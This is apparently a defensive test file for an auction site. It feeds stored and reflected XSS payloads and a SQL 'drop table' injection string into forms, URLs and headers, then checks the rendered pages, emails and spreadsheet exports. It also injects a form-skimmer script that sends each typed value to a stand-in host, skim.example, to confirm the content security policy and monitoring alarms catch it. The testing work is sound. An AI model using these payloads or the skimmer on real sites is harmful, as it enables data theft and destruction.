// Our own pages: script typed into everything that can be typed into, and then a page changed on its way to people, which is how a shop's checkout is robbed.
import { Browser } from '../browser.mjs';
import { AT, sleep } from '../stage.mjs';
import { business, buy, sell, upload } from './things.mjs';

// if any of it ever runs, it says which one it was
const script = (n) => `<script>window.__ran=${n}</script>`, picture = (n) => `"><img src=x onerror="window.__ran=${n}">`, drawing = (n) => `</title><svg onload="window.__ran=${n}">`;
const braces = (n) => `{{constructor.constructor('window.__ran=${n}')()}}`, link = (n) => `javascript:window.__ran=${n}`;
const all = (n) => `${script(n)} ${picture(n)} ${drawing(n)} ${braces(n)} [see](${link(n)}) ' or 1=1; drop table lots; --`;
const WORDS = 'It starts every time and the tyres are good. ';

/** A session of one of ours, or a member's, put into a real browser. */
export async function wear(page, v) {
  await page.goto(`${AT}/help`);
  for (const [name, c] of v.jar) await page.send('Network.setCookie', { name, value: c.value, url: `${AT}${c.path}`, path: c.path, secure: true, httpOnly: !/tb_in/.test(name), sameSite: c.path === '/' ? 'Lax' : 'Strict' });
}

export async function typed(s, score) {
  const theo = await s.member('Theo', { money: 200 }), mia = await s.member('Mia', { money: 200 }), stella = await business(s, 'Stella');
  const took = [], put = async (what, r) => { took.push([what, r.status, r.status < 400 ? '' : r.said?.error]); return r; };
  // ---- typed in by him, and by a business that's as bad
  const his = await sell(theo, { title: `Mirror ${picture(1)}`.slice(0, 78), description: `${WORDS}${all(2)}` }).catch(() => sell(theo, { description: `${WORDS}${all(2)}` }));
  const hers = await sell(mia);
  await put('a question', await theo.v.post('/api/questions', { lotId: hers, question: `${WORDS}${all(3)}` }));
  const q = await s.one('select id from lot_questions where lot_id = $1 order by id desc limit 1', [hers]);
  if (q) await put('an answer', await mia.v.post('/api/seller/questions', { id: q, answer: `${WORDS}${all(4)}` }));
  await put('a report', await theo.v.post('/api/reports', { lotId: hers, type: `Something else ${picture(5)}`, details: all(5) }));
  await put('a message to us', await s.visitor().post('/api/contact', { name: `Ray ${script(6)}`, email: 'ray@rehearsal.test', topic: picture(6), message: `${WORDS}${all(6)}` }));
  const page = { slug: stella.shop, name: stella.trading, tagline: `Good ${picture(7)}`.slice(0, 78), about: `${WORDS}${all(7)}`, colour: '#3DDC97', pages: [{ title: 'Delivery <b>now</b>', body: `${WORDS}${all(7)}` }], suburb: 'Toowoomba', state: 'QLD' };
  score.holds('a store’s website can’t be script', (await stella.v.post('/api/stores', { ...page, website: link(7) })).status === 400);
  await put('a store’s page', await stella.v.post('/api/stores', page));
  const invoice = await buy(s, theo, hers);
  await s.db.query(`update invoices set created_at = created_at - interval '9 days' where id = $1`, [invoice]);
  await put('a dispute report', await upload(theo.v, '/api/disputes', { invoiceId: invoice, reason: 'cant_arrange', body: `${WORDS}${all(8)}` }, []));
  await put('what somebody wrote about a sale', await mia.v.post('/api/feedback', { invoiceId: invoice, rating: 'positive', comment: `${WORDS}${picture(9)}`.slice(0, 250) }));
  // what the page itself says about how it's going, which our own team reads
  await put('a fault in a page', await s.visitor().post('/api/errors', { m: all(10), n: script(10), s: `Error: ${all(10)}\n    at x (${AT}/main.js:1:1)`, p: `/lot/1${picture(10)}`, k: 'error', r: picture(10) }));
  await put('a visit', await s.visitor({ agent: `Mozilla/5.0 (${script(11)})` }).post('/api/t', { k: 'view', p: `/stores/${picture(11)}`, r: `https://x.example/${script(11)}`, u: { s: script(11), m: picture(11), c: all(11).slice(0, 60) }, m: 0 }));
  const odd = s.visitor({ agent: `Mozilla/5.0 (Windows NT 10.0) ${script(12)} Chrome/147` }), check = await odd.login(theo.email, theo.password); // (the device's name is in an email)
  await put('a device’s name', check.r);
  score.holds('most of it is taken as it’s typed, as words', took.filter(([, x]) => x < 400).length >= 6, took.filter(([, x]) => x >= 400).map(([w, x, y]) => `${w}: ${x} ${y}`).join('; '));
  await s.cron();

  // ---- and then looked at, by everybody who'd see it
  const sam = await s.mate('Sam', ['owner']);
  await s.settled();
  await s.touch(sam);
  const error = await s.one(`select id from app_errors order by last_seen desc limit 1`), dispute = await s.one('select id from trade_disputes order by id desc limit 1');
  const see = {
    anybody: [`/lot/${his}`, `/lot/${hers}`, `/stores/${stella.shop}`, '/auctions?cat=car-parts&sort=newest', `/auctions?q=${encodeURIComponent(all(20))}`, `/stores?q=${encodeURIComponent(picture(21))}`, `/dealers?q=${encodeURIComponent(script(22))}`, `/signin?next=${encodeURIComponent(link(23))}`,
      `/lot/${encodeURIComponent(picture(24))}`, `/help#${encodeURIComponent(picture(25))}`, `/members/${encodeURIComponent(script(26))}`, `/api/lots/search?q=${encodeURIComponent(script(27))}`, `/value-my-car?make=${encodeURIComponent(picture(28))}`, `/compare?ids=${encodeURIComponent(script(29))}`],
    her: ['/account', '/account/notifications', '/sell/dashboard', `/account/invoices/${invoice}`, '/watchlist', '/account/security', `/account/disputes/${dispute}`],
    'one of our own': ['/admin', '/admin/queue', '/admin/reports', '/admin/messages', '/admin/questions', `/admin/listings/${his}`, `/admin/users/${theo.id}`, '/admin/health', `/admin/health/errors/${error}`, '/admin/insights', `/admin/disputes?d=${dispute}`, '/admin/stores', '/admin/security', '/admin/alarms'],
  };
  const chrome = await Browser.open({ trust: s.certs.fingerprint });
  const ran = [], stopped = new Map(), empty = [];
  let pagesSeen = 0;
  try {
    for (const [who, list] of Object.entries(see)) {
      const p = await chrome.page({ apart: true });
      if (who === 'her') await wear(p, mia.v);
      if (who === 'one of our own') await wear(p, sam.v);
      for (const at of list) {
        await p.goto(`${AT}${at}`, { settle: 900 });
        pagesSeen += 1;
        const x = await p.run('window.__ran');
        if (x !== undefined) ran.push(`${who}: ${at.slice(0, 60)} ran number ${x}`);
        const text = await p.run('document.body.innerText.length');
        if (!at.startsWith('/api/') && text < 120) empty.push(`${at.slice(0, 50)} (${text})`);
        for (const r of p.refused.splice(0)) stopped.set(`${r.why} ${String(r.what).slice(0, 60)} on ${at.slice(0, 50)}`, (stopped.get(`${r.why} ${r.what}`) ?? 0) + 1);
        for (const line of p.said.splice(0)) if (/a box came up/.test(line)) ran.push(`${who}: ${at.slice(0, 60)}: ${line}`);
      }
      await p.close();
    }
  } finally { await chrome.close(); }
  score.tried('opened in a real browser, by everybody who’d see it', pagesSeen, ran.length, ran.slice(0, 6).join('; '));
  score.holds('and each page had something on it', !empty.length, empty.slice(0, 6).join('; '));
  score.holds('nothing of ours was stopped by our own rules either', !stopped.size, [...stopped.keys()].slice(0, 6).join('; '));
  // ---- in emails, and in the spreadsheets
  const mails = s.world.emails.filter((m) => /__ran=/.test(`${m.html}${m.text}`)), raw = mails.filter((m) => /<script>window|<img src=x|<svg onload/i.test(m.html ?? ''));
  score.tried('in the emails we send', mails.length, raw.length, raw.slice(0, 3).map((m) => m.subject).join('; '));
  const sheets = [];
  for (const at of ['/api/seller/report', `/api/admin-export/leads?kind=all`]) { const r = await (at.startsWith('/api/admin') ? sam : theo).v.get(at); if (r.status === 200 && /(^|[\r\n,])"?[=+@]|(^|[\r\n,])"?-[^\d]/.test(r.text)) sheets.push(at); }
  score.tried('in the spreadsheets, as something a spreadsheet would run', 2, sheets.length, sheets.join(', '));
}

/** What somebody who'd got between us and everybody would put in a page: theirs, written in, and theirs, fetched. */
const SKIMMER = '<script>window.__ran=1;document.addEventListener("input",function(e){fetch("https://skim.example/?"+e.target.value)})</script><script src="https://skim.example/s.js"></script><img src="x" onerror="window.__ran=2">';

export async function pages(s, score) {
  const mia = await s.member('Mia');
  const open = async (what, change, at = '/signin') => {
    s.change = change;
    const chrome = await Browser.open({ trust: s.certs.fingerprint });
    try {
      const p = await chrome.page();
      await p.goto(`${AT}${at}`, { settle: 1500 });
      const ran = await p.run('window.__ran'), out = p.asks.filter((x) => x.url && !x.url.startsWith(AT) && !/^(data|blob|about|chrome)/.test(x.url) && x.status).map((x) => x.url);
      return { ran, out, there: await p.run(() => document.documentElement.outerHTML.includes('skim.example')), refused: p.refused, said: p.said, works: await p.run('!!document.querySelector("main")'), what };
    } finally { s.change = null; await chrome.close(); }
  };
  const html = (add) => (at, r) => (String(r.headers['content-type']).includes('text/html') ? (body) => body.replace('</body>', `${add}</body>`) : null);
  const first = await open('as it is', null);
  score.holds('a page as we made it: nothing of ours is stopped', !first.refused.length && !first.said.some((x) => /error|refused|violat/i.test(x)) && first.works, [...first.refused.map((r) => `${r.why}: ${r.what}`), ...first.said].slice(0, 4).join('; '));

  // and gone through as a person does, from one to the next: every page the header and the footer go to, and a listing
  const walker = await Browser.open({ trust: s.certs.fingerprint });
  const wrong = [];
  let seen = 0;
  try {
    const p = await walker.page();
    await p.goto(`${AT}/`, { settle: 2500 });
    await p.run('window.__same = 1');
    const press = async (at) => {
      const there = await p.until((x) => { const a = document.querySelector(`a[href="${x}"]`) ?? (x.endsWith('*') ? document.querySelector(`a[href^="${x.slice(0, -1)}"]`) : null); if (!a) return null; a.click(); return a.getAttribute('href'); }, 6000, at);
      if (!there) return void wrong.push(`no way to ${at}`);
      await p.until((x) => location.pathname === x.split(/[?#]/)[0], 6000, there);
      await sleep(300);
      seen += 1;
      if (!(await p.run('window.__same'))) {
        wrong.push(`${there} loaded the page again`);
        await p.run('window.__same = 1');
      }
      const said = [...p.refused.splice(0).map((r) => `${r.why}: ${r.what}`), ...p.said.splice(0).filter((x) => /^thrown/i.test(x) || /TypeError|NG0\d|TrustedS|violat/i.test(x))];
      if (said.length) wrong.push(`${there}: ${said[0].slice(0, 200)}`);
    };
    const links = await p.run(() => [...new Set([...document.querySelectorAll('header a[href^="/"], footer a[href^="/"]')].map((a) => a.getAttribute('href')))]);
    for (const at of links) await press(at);
    await press('/auctions').catch(() => undefined);
    await press('/lot/*');
  } finally { await walker.close(); }
  score.holds(`and ${seen} of them gone through one after another, as a person does: nothing of ours is stopped or breaks`, seen > 20 && !wrong.length, wrong.slice(0, 6).join('; '));

  const from = Date.now();
  const skim = await open('a skimmer in the page', html(SKIMMER));
  score.holds('a script really is put into a page on its way', skim.there && skim.refused.length >= 2, `the browser refused ${skim.refused.length}`);
  score.tried('and it’s tried three ways', 3, (skim.ran !== undefined ? 1 : 0) + skim.out.length, skim.ran !== undefined ? `number ${skim.ran} ran` : skim.out.join(', ') || `the browser refused ${skim.refused.length}`);
  score.knew('we hear of it from the browsers that refused it', await s.until(async () => (await s.one(`select count(*) from journey_minutes where journey = 'blocked' and at > now() - interval '5 minutes'`)) > 0 || (await s.rows(`select 1 from app_errors where last_seen > to_timestamp($1 / 1000.0) and (message ilike '%skim.example%' or name ilike '%blocked%')`, [from])).length, 90_000, { clock: true }), 95);

  // one of our own files, changed where it's kept
  const main = await open('one of our own files changed', (at) => (/^\/main-[\w-]+\.js$/.test(at) ? (body) => `window.__ran=3;${body}` : null));
  score.tried('one of our own files changed on its way', 1, main.ran === undefined ? 0 : 1, main.ran === undefined ? 'its fingerprint’s in the page, so no browser runs it' : '');

  // and everything changed at once, its rules and all: nothing in a page could stop that, so we look at them ourselves, every five minutes (a round
  // brought forward here). First as they are, with everything a page of ours has in it: an alarm over nothing is one nobody gets up for the next time
  const round = async () => {
    await s.db.query(`update rounds set at = at - interval '10 minutes'; update health_marks set at = at - interval '10 minutes' where key = 'rounds'`);
    return s.until(async () => (await s.rows(`select steps from rounds where at > now() - interval '5 minutes' order by at desc limit 1`))[0]?.steps.find((x) => x.key === 'ours'), 90_000);
  };
  const fine = await round();
  score.holds('our own robot goes round our pages as they are, and has nothing to say', fine?.said.ok === true && !(await s.alarms()).some((a) => a.key === 'website.changed'), fine?.said.why ?? '');
  const rules = (add) => (at, r) => { if (!String(r.headers['content-type']).includes('text/html')) return null; delete r.headers['content-security-policy']; return (body) => body.replace('</body>', `${add}</body>`); };
  s.change = rules(SKIMMER);
  const sees = await round(), rang = (await s.alarms()).find((a) => a.key === 'website.changed');
  s.change = null;
  score.knew('somebody who holds the edge itself changes our pages and their rules: our own robot sees they aren’t ours the next time it goes round', rang && sees, 60);
  score.holds('and says what’s been put in them', /script|no rules/.test(rang?.detail ?? ''), rang?.detail);
  score.still('until it does, whoever opened a page in those minutes would have been given theirs: that’s what an alarm that wakes somebody is for, and why the edge’s own account is locked with a passkey (infra/README.md, step 32)');
  void mia; void sleep;
}
